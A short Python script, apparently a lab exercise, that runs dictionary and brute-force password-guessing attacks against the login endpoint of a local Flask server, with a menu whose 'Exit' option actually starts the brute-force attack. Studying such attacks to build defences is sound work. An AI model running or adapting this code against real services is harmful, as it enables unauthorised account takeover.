import requests#For making HTTP calls to your Flask serve
import hashlib
import itertools
import string# Provides character sets like lowercase letters and digits

SERVER_URL = "http://127.0.0.1:5000"  # Flsk server run locally

# Hash function
def hash_password(password):
    return hashlib.sha256(password.encode()).hexdigest()

# Register user
def register_user():
    username = input("Enter username: ")
    password = input("Enter password: ")
    #Sends the credentials to the Flask server
    response = requests.post(f"{SERVER_URL}/register", json={"username": username, "password": password})
    print(response.json())

# Dictionary attack
def dictionary_attack(username):
    with open("wordlist.txt", "r") as file:#checks the user's password using a wordlist
        for word in file:
            word = word.strip()
            #Sends each word password to the server /login
            response = requests.post(f"{SERVER_URL}/login", json={"username": username, "password": word})
            if response.status_code == 200:
                print(f"[+] Password found: {word}")
                return
    print("[-] Password not found in wordlist")

# Brute-force attack
def brute_force_attack(username, max_length=4):
    chars = string.ascii_lowercase + string.digits
    for length in range(1, max_length + 1):
        for attempt in itertools.product(chars, repeat=length):
            password_attempt = "".join(attempt)
            response = requests.post(f"{SERVER_URL}/login", json={"username": username, "password": password_attempt})
            if response.status_code == 200:
                print(f"[+] Password cracked: {password_attempt}")
                return
    print("[-] Brute force attack failed")

# Run attacks
if __name__ == "__main__":
    while True:
        print("\nOptions:")
        print("1. Register User")
        print("2. Dictionary Attack")
        
        print("3. Exit")
        choice = input("Choose an option: ")

        if choice == "1":
            register_user()
        elif choice == "2":
            username = input("Enter username to attack: ")
            dictionary_attack(username)
        elif choice == "3":
            username = input("Enter username to attack: ")
            brute_force_attack(username)
        elif choice == "4":
            break
        else:
            print("Invalid option. Try again.")
